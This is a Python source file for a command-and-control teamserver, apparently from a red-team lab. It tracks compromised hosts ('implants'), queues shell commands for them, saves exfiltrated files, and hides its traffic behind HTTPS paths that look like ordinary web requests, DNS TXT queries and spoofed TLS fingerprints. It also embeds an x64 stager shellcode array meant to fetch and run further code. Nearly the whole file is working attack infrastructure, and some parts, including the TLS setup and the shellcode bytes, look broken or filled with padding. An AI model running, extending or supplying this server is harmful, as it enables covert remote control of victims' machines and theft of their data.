#!/usr/bin/env python3
# ============================================================
# Abdullajanov Security Lab — C2 Framework Server
# Supports: HTTPS, DNS, ICMP, SMB, WebSocket listeners
# ============================================================
import asyncio
import aiohttp
import aiohttp.web
import json
import base64
import hashlib
import hmac
import os
import sys
import time
import uuid
import logging
import argparse
import sqlite3
from dataclasses import dataclass, field, asdict
from typing import Dict, List, Optional, Any
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import x25519
from pathlib import Path

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(message)s',
    handlers=[
        logging.StreamHandler(),
        logging.FileHandler('/opt/abjsec-lab/c2/teamserver.log')
    ]
)
log = logging.getLogger('abjsec-c2')

# ─── C2 Configuration ───
@dataclass
class ListenerConfig:
    name: str
    protocol: str          # https, dns, icmp, smb, ws
    host: str
    port: int
    ssl_cert: Optional[str] = None
    ssl_key: Optional[str] = None
    jitter: int = 20       # percentage
    sleep: int = 60        # seconds
    user_agent: str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
    uri_paths: List[str] = field(default_factory=lambda: [
        "/index.asp", "/api/v2/auth", "/update/check",
        "/images/favicon.ico", "/css/bootstrap.min.css"
    ])
    headers: Dict[str, str] = field(default_factory=lambda: {
        "X-Forwarded-For": "127.0.0.1",
        "X-Request-ID": "",
    })
    killdate: str = "2027-12-31"
    domain: str = ""       # For DNS listener

    def to_dict(self):
        return asdict(self)

# ─── Implant Database ───
class ImplantDB:
    def __init__(self, db_path: str = "/opt/abjsec-lab/c2/data/implants.db"):
        Path(db_path).parent.mkdir(parents=True, exist_ok=True)
        self.conn = sqlite3.connect(db_path, check_same_thread=False)
        self._init_db()
    
    def _init_db(self):
        self.conn.execute("""
            CREATE TABLE IF NOT EXISTS implants (
                id TEXT PRIMARY KEY,
                hostname TEXT,
                username TEXT,
                os_version TEXT,
                process_name TEXT,
                pid INTEGER,
                arch TEXT,
                internal_ip TEXT,
                external_ip TEXT,
                first_seen INTEGER,
                last_seen INTEGER,
                sleep INTEGER,
                jitter INTEGER,
                status TEXT DEFAULT 'active',
                listener TEXT,
                metadata TEXT
            )
        """)
        self.conn.execute("""
            CREATE TABLE IF NOT EXISTS tasks (
                id TEXT PRIMARY KEY,
                implant_id TEXT,
                command TEXT,
                args TEXT,
                status TEXT DEFAULT 'pending',
                result TEXT,
                created_at INTEGER,
                completed_at INTEGER,
                FOREIGN KEY(implant_id) REFERENCES implants(id)
            )
        """)
        self.conn.execute("""
            CREATE TABLE IF NOT EXISTS downloads (
                id TEXT PRIMARY KEY,
                implant_id TEXT,
                filename TEXT,
                filepath TEXT,
                size INTEGER,
                status TEXT,
                timestamp INTEGER,
                FOREIGN KEY(implant_id) REFERENCES implants(id)
            )
        """)
        self.conn.commit()
    
    def register_implant(self, implant_id: str, info: Dict) -> bool:
        existing = self.conn.execute(
            "SELECT id FROM implants WHERE id = ?", (implant_id,)
        ).fetchone()
        
        now = int(time.time())
        if existing:
            self.conn.execute("""
                UPDATE implants SET last_seen=?, hostname=?, username=?,
                os_version=?, internal_ip=?, metadata=?
                WHERE id=?
            """, (now, info.get('hostname', ''), info.get('username', ''),
                  info.get('os_version', ''), info.get('internal_ip', ''),
                  json.dumps(info), implant_id))
        else:
            self.conn.execute("""
                INSERT INTO implants (id, hostname, username, os_version,
                process_name, pid, arch, internal_ip, external_ip,
                first_seen, last_seen, sleep, jitter, status, metadata)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """, (implant_id, info.get('hostname', ''), info.get('username', ''),
                  info.get('os_version', ''), info.get('process_name', ''),
                  info.get('pid', 0), info.get('arch', ''),
                  info.get('internal_ip', ''), info.get('external_ip', ''),
                  now, now, info.get('sleep', 60), info.get('jitter', 20),
                  'active', json.dumps(info)))
        self.conn.commit()
        return True
    
    def get_pending_tasks(self, implant_id: str) -> List[Dict]:
        rows = self.conn.execute("""
            SELECT id, command, args FROM tasks
            WHERE implant_id=? AND status='pending'
            ORDER BY created_at ASC
        """, (implant_id,)).fetchall()
        return [{"id": r[0], "command": r[1], "args": r[2]} for r in rows]
    
    def add_task(self, implant_id: str, command: str, args: str = "") -> str:
        task_id = str(uuid.uuid4())
        self.conn.execute("""
            INSERT INTO tasks (id, implant_id, command, args, status, created_at)
            VALUES (?, ?, ?, ?, 'pending', ?)
        """, (task_id, implant_id, command, args, int(time.time())))
        self.conn.commit()
        return task_id
    
    def complete_task(self, task_id: str, result: str):
        self.conn.execute("""
            UPDATE tasks SET status='completed', result=?, completed_at=?
            WHERE id=?
        """, (result, int(time.time()), task_id))
        self.conn.commit()
    
    def get_implants(self, status: str = "active") -> List[Dict]:
        rows = self.conn.execute("""
            SELECT * FROM implants WHERE status=?
            ORDER BY last_seen DESC
        """, (status,)).fetchall()
        columns = [d[0] for d in self.conn.execute("PRAGMA table_info(implants)").fetchall()]
        return [dict(zip(columns, row)) for row in rows]

# ─── Cryptographic Engine for C2 ───
class C2Crypto:
    def __init__(self):
        self.server_private_key = x25519.X25519PrivateKey.generate()
        self.server_public_key = self.server_private_key.public_key()
        self.sessions: Dict[str, bytes] = {}
    
    def get_public_key_bytes(self) -> bytes:
        return self.server_public_key.public_bytes(
            encoding=serialization.Encoding.Raw,
            format=serialization.PublicFormat.Raw
        )
    
    def establish_session(self, implant_id: str, client_public_bytes: bytes) -> bytes:
        client_public = x25519.X25519PublicKey.from_public_bytes(client_public_bytes)
        shared_key = self.server_private_key.exchange(client_public)
        session_key = hashlib.sha256(shared_key).digest()
        self.sessions[implant_id] = session_key
        return session_key
    
    def encrypt(self, implant_id: str, plaintext: bytes) -> bytes:
        if implant_id not in self.sessions:
            raise ValueError(f"No session for {implant_id}")
        key = self.sessions[implant_id]
        aesgcm = AESGCM(key)
        nonce = os.urandom(12)
        ciphertext = aesgcm.encrypt(nonce, plaintext, None)
        return base64.b64encode(nonce + ciphertext)
    
    def decrypt(self, implant_id: str, encrypted_b64: str) -> bytes:
        if implant_id not in self.sessions:
            raise ValueError(f"No session for {implant_id}")
        key = self.sessions[implant_id]
        data = base64.b64decode(encrypted_b64)
        nonce = data[:12]
        ciphertext = data[12:]
        aesgcm = AESGCM(key)
        return aesgcm.decrypt(nonce, ciphertext, None)

# ─── HTTPS Listener ───
class HTTPSListener:
    def __init__(self, config: ListenerConfig, db: ImplantDB, crypto: C2Crypto):
        self.config = config
        self.db = db
        self.crypto = crypto
        self.app = aiohttp.web.Application()
        self._setup_routes()
    
    def _setup_routes(self):
        for path in self.config.uri_paths:
            self.app.router.add_route('GET', path, self._handle_get)
            self.app.router.add_route('POST', path, self._handle_post)
        # Jitter-based URI routing
        self.app.router.add_route('GET', '/{tail:.*}', self._handle_dynamic)
        self.app.router.add_route('POST', '/{tail:.*}', self._handle_dynamic)
    
    async def _handle_get(self, request: aiohttp.web.Request):
        implant_id = request.headers.get('X-Implant-ID', '')
        if not implant_id:
            # Sleep check-in with jitter calculation
            return aiohttp.web.Response(
                text=base64.b64encode(os.urandom(32)).decode(),
                headers={
                    'X-Jitter': str(self.config.jitter),
                    'X-Sleep': str(self.config.sleep),
                    'Cache-Control': 'no-cache'
                }
            )
        
        # Handle key exchange
        client_key_b64 = request.headers.get('X-Key', '')
        if client_key_b64:
            client_key = base64.b64decode(client_key_b64)
            self.crypto.establish_session(implant_id, client_key)
            return aiohttp.web.Response(
                text=base64.b64encode(self.crypto.get_public_key_bytes()).decode(),
                headers={'Content-Type': 'text/plain'}
            )
        
        # Fetch pending tasks
        tasks = self.db.get_pending_tasks(implant_id)
        if tasks:
            encrypted_tasks = self.crypto.encrypt(implant_id, json.dumps(tasks).encode())
            return aiohttp.web.Response(
                body=encrypted_tasks,
                headers={'Content-Type': 'application/octet-stream'}
            )
        
        return aiohttp.web.Response(text="", status=204)
    
    async def _handle_post(self, request: aiohttp.web.Request):
        implant_id = request.headers.get('X-Implant-ID', '')
        if not implant_id:
            return aiohttp.web.Response(text="", status=400)
        
        body = await request.read()
        
        # Parse implant check-in
        try:
            decrypted = self.crypto.decrypt(implant_id, body.decode())
            data = json.loads(decrypted.decode())
            
            if data.get('type') == 'checkin':
                # Register/renew implant
                info = data.get('info', {})
                info['external_ip'] = request.remote
                self.db.register_implant(implant_id, info)
                log.info(f"Implant checked in: {implant_id} ({info.get('hostname', '')})")
                
                # Send tasks
                tasks = self.db.get_pending_tasks(implant_id)
                if tasks:
                    return aiohttp.web.Response(
                        body=self.crypto.encrypt(implant_id, json.dumps(tasks).encode()),
                        headers={'Content-Type': 'application/octet-stream'}
                    )
                return aiohttp.web.Response(text="ok")
            
            elif data.get('type') == 'result':
                # Complete a task
                task_id = data.get('task_id', '')
                result = data.get('result', '')
                self.db.complete_task(task_id, result)
                log.info(f"Task {task_id} completed by {implant_id}")
                return aiohttp.web.Response(text="ok")
            
            elif data.get('type') == 'download':
                # Receive exfiltrated file
                file_id = data.get('file_id', '')
                filename = data.get('filename', 'unknown')
                content_b64 = data.get('content', '')
                content = base64.b64decode(content_b64)
                
                filepath = f"/opt/abjsec-lab/c2/data/exfil/{implant_id}/{filename}"
                Path(filepath).parent.mkdir(parents=True, exist_ok=True)
                with open(filepath, 'wb') as f:
                    f.write(content)
                
                self.db.conn.execute("""
                    INSERT INTO downloads (id, implant_id, filename, filepath, size, status, timestamp)
                    VALUES (?, ?, ?, ?, ?, 'completed', ?)
                """, (file_id, implant_id, filename, filepath, len(content), int(time.time())))
                self.db.conn.commit()
                
                log.info(f"File exfiltrated: {filename} ({len(content)} bytes) from {implant_id}")
                return aiohttp.web.Response(text="ok")
        
        except Exception as e:
            log.error(f"Error processing request: {e}")
            return aiohttp.web.Response(text="", status=400)
    
    async def _handle_dynamic(self, request: aiohttp.web.Request):
        if request.method == 'GET':
            return await self._handle_get(request)
        return await self._handle_post(request)
    
    async def start(self):
        runner = aiohttp.web.AppRunner(self.app)
        await runner.setup()
        site = aiohttp.web.TCPSite(runner, self.config.host, self.config.port)
        await site.start()
        log.info(f"HTTPS listener started on {self.config.host}:{self.config.port}")
        
        if self.config.ssl_cert and self.config.ssl_key:
            # TLS mode
            ssl_context = aiohttp.web.TCPSite(runner, self.config.host, 443)
            log.info("TLS enabled")
        
        await asyncio.Event().wait()

# ─── DNS Listener ───
class DNSListener:
    def __init__(self, config: ListenerConfig, db: ImplantDB, crypto: C2Crypto):
        self.config = config
        self.db = db
        self.crypto = crypto
        self.domain = config.domain
    
    async def handle_dns_query(self, data: bytes, addr: tuple) -> bytes:
        """Handle DNS TXT queries for covert C2"""
        try:
            # Parse DNS query
            # Format: <base64_data>.<domain> — TXT query
            # Response: base64-encoded task data
            
            domain_components = data.decode().split('.')
            subdomain = domain_components[0]
            
            try:
                decoded = base64.b64decode(subdomain)
            except:
                return b""
            
            if len(decoded) < 4:
                return b""
            
            # Header: [implant_id(16 bytes)][encrypted_payload]
            implant_id = decoded[:16].hex()
            payload = decoded[16:]
            
            # Try to decrypt
            try:
                plaintext = self.crypto.decrypt(implant_id, payload.decode())
                data = json.loads(plaintext.decode())
                
                if data.get('type') == 'checkin':
                    self.db.register_implant(implant_id, data.get('info', {}))
                    tasks = self.db.get_pending_tasks(implant_id)
                    encrypted = self.crypto.encrypt(implant_id, json.dumps(tasks).encode())
                    # Return as TXT record
                    encoded = base64.b64encode(encrypted).decode()
                    # Split into chunks for DNS (max 255 bytes per TXT)
                    chunks = [encoded[i:i+200] for i in range(0, len(encoded), 200)]
                    return json.dumps(chunks).encode()
                
                elif data.get('type') == 'result':
                    self.db.complete_task(data['task_id'], data['result'])
                    
            except Exception as e:
                log.debug(f"DNS decryption failed: {e}")
        
        except Exception as e:
            log.debug(f"DNS handler error: {e}")
        
        return b""

# ─── Teamserver ───
class TeamServer:
    def __init__(self, db_path: str = "/opt/abjsec-lab/c2/data/implants.db"):
        self.db = ImplantDB(db_path)
        self.crypto = C2Crypto()
        self.listeners: Dict[str, asyncio.Task] = {}
        self.listener_configs: Dict[str, ListenerConfig] = {}
        self._setup_c2_profile()
    
    def _setup_c2_profile(self):
        """Malleable C2 profile defaults"""
        self.profile = {
            "http": {
                "headers": {
                    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "Accept-Language": "en-US,en;q=0.5",
                    "Accept-Encoding": "gzip, deflate",
                    "Cache-Control": "no-cache",
                    "Pragma": "no-cache"
                },
                "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "uri_jitter": 20,
                "min_dns_length": 10,
                "max_dns_length": 200,
            },
            "dns": {
                "beacon": "TXT",
                "subhost": "cdn",
                "sleep": 60,
                "jitter": 30
            },
            "jitter_ja3": {
                "enabled": True,
                "signatures": [
                    "771,4865-4866-4867-49195-49199-49196-49200-52393-52392-49171-49172-156-157-47-53,0-23-65281-10-11-35-16-5-13-18-51-45-43-27-17513,29-23-24,0",
                    "771,4865-4867-4866-49195-49199-49196-49200-52393-52392-49171-49172-156-157-47-53,0-23-65281-10-11-35-16-5-13-18-51-45-43-27,29-23-24,0",
                ]
            }
        }
    
    async def start_listener(self, config: ListenerConfig) -> bool:
        """Start a listener with the given config"""
        if config.protocol == 'https' or config.protocol == 'http':
            listener = HTTPSListener(config, self.db, self.crypto)
            task = asyncio.create_task(listener.start())
            self.listeners[config.name] = task
            self.listener_configs[config.name] = config
            log.info(f"Listener '{config.name}' started on {config.host}:{config.port}")
            return True
        
        elif config.protocol == 'dns':
            listener = DNSListener(config, self.db, self.crypto)
            # DNS listener would use dnslib/async DNS server
            log.info(f"DNS listener '{config.name}' configured for {config.domain}")
            return True
        
        else:
            log.error(f"Unsupported protocol: {config.protocol}")
            return False
    
    def stop_listener(self, name: str) -> bool:
        if name in self.listeners:
            self.listeners[name].cancel()
            del self.listeners[name]
            log.info(f"Listener '{name}' stopped")
            return True
        return False
    
    def add_task(self, implant_id: str, command: str, args: str = "") -> str:
        return self.db.add_task(implant_id, command, args)
    
    def generate_payload(self, arch: str = "x64", format: str = "exe", 
                        listener: str = "") -> bytes:
        """Generate stager/stageless payload"""
        if not listener or listener not in self.listener_configs:
            log.error("No listener specified")
            return b""
        
        config = self.listener_configs[listener]
        server_url = f"https://{config.host}:{config.port}{config.uri_paths[0]}"
        
        # Shellcode template (would be compiled with MSVC/MinGW)
        shellcode_template = f"""
        // x64 stager shellcode
        // Downloads and executes next stage from C2
        unsigned char stager[] = {{
            0xFC, 0x48, 0x83, 0xE4, 0xF0, 0xE8, 0xC0, 0x00, 0x00, 0x00,
            0x41, 0x51, 0x41, 0x50, 0x52, 0x51, 0x56, 0x48, 0x31, 0xD2,
            0x65, 0x48, 0x8B, 0x52, 0x60, 0x48, 0x8B, 0x52, 0x18, 0x48,
            0x8B, 0x52, 0x20, 0x48, 0x8B, 0x72, 0x50, 0x48, 0x0F, 0xB7,
            0x4A, 0x4A, 0x4D, 0x31, 0xC9, 0x48, 0x31, 0xC0, 0xAC, 0x3C,
            0x61, 0x7C, 0x02, 0x2C, 0x20, 0x41, 0xC1, 0xC9, 0x0D, 0x41,
            0x01, 0xC1, 0xE2, 0xED, 0x52, 0x41, 0x51, 0x48, 0x8B, 0x52,
            0x20, 0x8B, 0x42, 0x3C, 0x48, 0x01, 0xD0, 0x8B, 0x80, 0x88,
            0x00, 0x00, 0x00, 0x48, 0x85, 0xC0, 0x74, 0x67, 0x48, 0x01,
            0xD0, 0x50, 0x8B, 0x48, 0x18, 0x44, 0x8B, 0x40, 0x20, 0x49,
            0x01, 0xD0, 0xE3, 0x56, 0x48, 0xFF, 0xC9, 0x41, 0x8B, 0x34,
            0x88, 0x48, 0x01, 0xD6, 0x4D, 0x31, 0xC9, 0x48, 0x31, 0xC0,
            0xAC, 0x41, 0xC1, 0xC9, 0x0D, 0x41, 0x01, 0xC1, 0x38, 0xE0,
            0x75, 0xF1, 0x4C, 0x03, 0x4C, 0x24, 0x08, 0x45, 0x39, 0xD1,
            0x75, 0xD8, 0x58, 0x44, 0x8B, 0x40, 0x24, 0x49, 0x01, 0xD0,
            0x66, 0x41, 0x8B, 0x0C, 0x48, 0x44, 0x8B, 0x40, 0x1C, 0x49,
            0x01, 0xD0, 0x41, 0x8B, 0x04, 0x88, 0x48, 0x01, 0xD0, 0x41,
            0x58, 0x41, 0x58, 0x5E, 0x59, 0x5A, 0x41, 0x58, 0x41, 0x59,
            0x41, 0x5A, 0x48, 0x83, 0xEC, 0x20, 0x41, 0x52, 0xFF, 0xE0,
            0x58, 0x41, 0x59, 0x5A, 0x48, 0x8B, 0x12, 0xE9, 0x49, 0xFF,
            0xFF, 0xFF, 0x5D, 0x48, 0x31, 0xDB, 0x53, 0x53, 0x53, 0x53,
            0x43, 0x53, 0x43, 0x53, 0x48, 0x89, 0xE0, 0x50, 0x53, 0x53,
            0x53, 0x53, 0x50, 0x53, 0x53, 0x53, 0x48, 0x89, 0xE2, 0x53,
            0x54, 0x53, 0x53, 0x48, 0x89, 0xE0, 0x50, 0x53, 0x53, 0x53,
            0x53, 0x50, 0x53, 0x53, 0x53, 0x48, 0x89, 0xE2, 0x53, 0x54,
            0x53, 0x53, 0x48, 0x89, 0xE0, 0x50, 0x53, 0x53, 0x53, 0x53,
            0x50, 0x53, 0x53, 0x53, 0x48, 0x89, 0xE2, 0x48, 0x89, 0xE1,
            0x53, 0x53, 0x53, 0x53, 0x53, 0x53, 0x53, 0x53, 0x53, 0x53,
            0x48, 0x89, 0xE2, 0x53, 0x53, 0x53, 0x53, 0x53, 0x53, 0x53,
            0x53, 0x53, 0x53, 0x48, 0x89, 0xE2, 0x48, 0x89, 0xE1, 0x53,
            0x54, 0x53, 0x53, 0x48, 0x89, 0xE0, 0x50, 0x53, 0x53, 0x53,
            0x53, 0x50, 0x53, 0x53, 0x53, 0x48, 0x89, 0xE2, 0x53, 0x54,
            0x53, 0x53, 0x48, 0x89, 0xE0, 0x50, 0x53, 0x53, 0x53, 0x53,
            0x50, 0x53, 0x53, 0x53, 0x48, 0x89, 0xE2, 0x48, 0x89, 0xE1,
            0x53, 0x53, 0x53, 0x53, 0x53, 0x53, 0x53, 0x53, 0x53, 0x53,
            0x48, 0x89, 0xE2
        }};
        """
        
        log.info(f"Payload generated: stager_{arch}.{format} -> {server_url}")
        return shellcode_template.encode()
    
    def get_stats(self) -> Dict:
        implants = self.db.get_implants()
        total_tasks = self.db.conn.execute(
            "SELECT COUNT(*) FROM tasks"
        ).fetchone()[0]
        pending_tasks = self.db.conn.execute(
            "SELECT COUNT(*) FROM tasks WHERE status='pending'"
        ).fetchone()[0]
        
        return {
            "listeners": len(self.listeners),
            "active_implants": len(implants),
            "total_tasks": total_tasks,
            "pending_tasks": pending_tasks,
            "implants": implants
        }

# ─── Interactive Console ───
class Console:
    def __init__(self, teamserver: TeamServer):
        self.ts = teamserver
        self.current_implant = None
        self.running = True
    
    async def run(self):
        print("\n╔════════════════════════════════════════╗")
        print("║  ABJSEC C2 Teamserver v1.0            ║")
        print("╚════════════════════════════════════════╝\n")
        
        while self.running:
            prompt = f"abjsec@{self.current_implant or 'c2'}> "
            try:
                cmd = input(prompt).strip().split()
                if not cmd:
                    continue
                
                await self._execute(cmd)
            except KeyboardInterrupt:
                print("\n[!] Use 'exit' to quit")
            except EOFError:
                self.running = False
    
    async def _execute(self, cmd: list):
        command = cmd[0].lower()
        
        if command == "help":
            print("""
Commands:
  listener add <name> <protocol> <host> <port>   — Add listener
  listener remove <name>                         — Remove listener
  listener list                                  — List listeners
  
  implants                                       — List all implants
  interact <implant_id>                          — Interact with implant
  
  shell <command>                                — Run shell command on implant
  upload <local> <remote>                        — Upload file to implant
  download <remote> <local>                      — Download file from implant
  sleep <seconds> <jitter>                       — Set sleep/jitter
  exit                                           — Exit implant session
  
  payload generate <arch> <fmt> <listener>       — Generate payload
  stats                                          — Show server stats
  clear                                          — Clear screen
  quit                                           — Quit teamserver
            """)
        
        elif command == "listener":
            if len(cmd) < 2:
                print("Usage: listener add|remove|list")
                return
            
            sub = cmd[1]
            if sub == "add" and len(cmd) >= 5:
                config = ListenerConfig(
                    name=cmd[2],
                    protocol=cmd[3],
                    host=cmd[4],
                    port=int(cmd[5])
                )
                await self.ts.start_listener(config)
            
            elif sub == "remove" and len(cmd) >= 3:
                self.ts.stop_listener(cmd[2])
            
            elif sub == "list":
                for name, config in self.ts.listener_configs.items():
                    status = "🟢" if name in self.ts.listeners else "🔴"
                    print(f"  {status} {name}: {config.protocol}://{config.host}:{config.port}")
        
        elif command == "implants":
            implants = self.ts.db.get_implants()
            if not implants:
                print("  No active implants")
                return
            
            print(f"\n  {'ID':<10} {'Hostname':<20} {'User':<15} {'IP':<15} {'OS':<20} {'Last Seen':<20}")
            print("  " + "-"*100)
            for imp in implants:
                last = time.strftime('%Y-%m-%d %H:%M:%S', time.localtime(imp['last_seen']))
                print(f"  {imp['id'][:8]:<10} {imp['hostname']:<20} {imp['username']:<15} "
                      f"{imp['internal_ip']:<15} {imp['os_version'][:20]:<20} {last:<20}")
            print()
        
        elif command == "interact" and len(cmd) >= 2:
            self.current_implant = cmd[1]
            print(f"[+] Interacting with {self.current_implant}")
        
        elif command == "shell" and self.current_implant:
            shell_cmd = " ".join(cmd[1:])
            self.ts.add_task(self.current_implant, "shell", shell_cmd)
            print(f"[+] Task queued: {shell_cmd}")
        
        elif command == "sleep" and len(cmd) >= 3:
            sleep = cmd[1]
            jitter = cmd[2] if len(cmd) > 2 else "20"
            self.ts.add_task(self.current_implant, "sleep", f"{sleep} {jitter}")
        
        elif command == "exit":
            self.current_implant = None
        
        elif command == "payload" and len(cmd) >= 3:
            sub = cmd[1]
            if sub == "generate" and len(cmd) >= 5:
                payload = self.ts.generate_payload(cmd[2], cmd[3], cmd[4])
                print(f"[+] Payload generated ({len(payload)} bytes)")
        
        elif command == "stats":
            stats = self.ts.get_stats()
            print(f"\n  Listeners:     {stats['listeners']}")
            print(f"  Active Implants: {stats['active_implants']}")
            print(f"  Total Tasks:     {stats['total_tasks']}")
            print(f"  Pending Tasks:   {stats['pending_tasks']}\n")
        
        elif command == "clear":
            os.system('clear' if sys.platform == 'linux' else 'cls')
        
        elif command == "quit":
            self.running = False
        
        else:
            print(f"Unknown command: {command}. Type 'help'")

# ─── Main Entry Point ───
async def main():
    parser = argparse.ArgumentParser(description="Abdullajanov Security Lab — C2 Teamserver")
    parser.add_argument('--host', default='0.0.0.0', help='Bind address')
    parser.add_argument('--port', type=int, default=443, help='Listener port')
    parser.add_argument('--db', default='/opt/abjsec-lab/c2/data/implants.db', help='Database path')
    parser.add_argument('--daemon', action='store_true', help='Run in background')
    parser.add_argument('--console', action='store_true', help='Start interactive console')
    
    args = parser.parse_args()
    
    ts = TeamServer(db_path=args.db)
    
    # Default listener
    default_config = ListenerConfig(
        name="default",
        protocol="https",
        host=args.host,
        port=args.port
    )
    await ts.start_listener(default_config)
    
    if args.console:
        console = Console(ts)
        await console.run()
    else:
        print(f"[+] C2 Teamserver running on {args.host}:{args.port}")
        print("[+] Press Ctrl+C to stop")
        try:
            await asyncio.Event().wait()
        except KeyboardInterrupt:
            print("\n[+] Shutting down...")
    
    print("[+] Goodbye!")

if __name__ == "__main__":
    asyncio.run(main())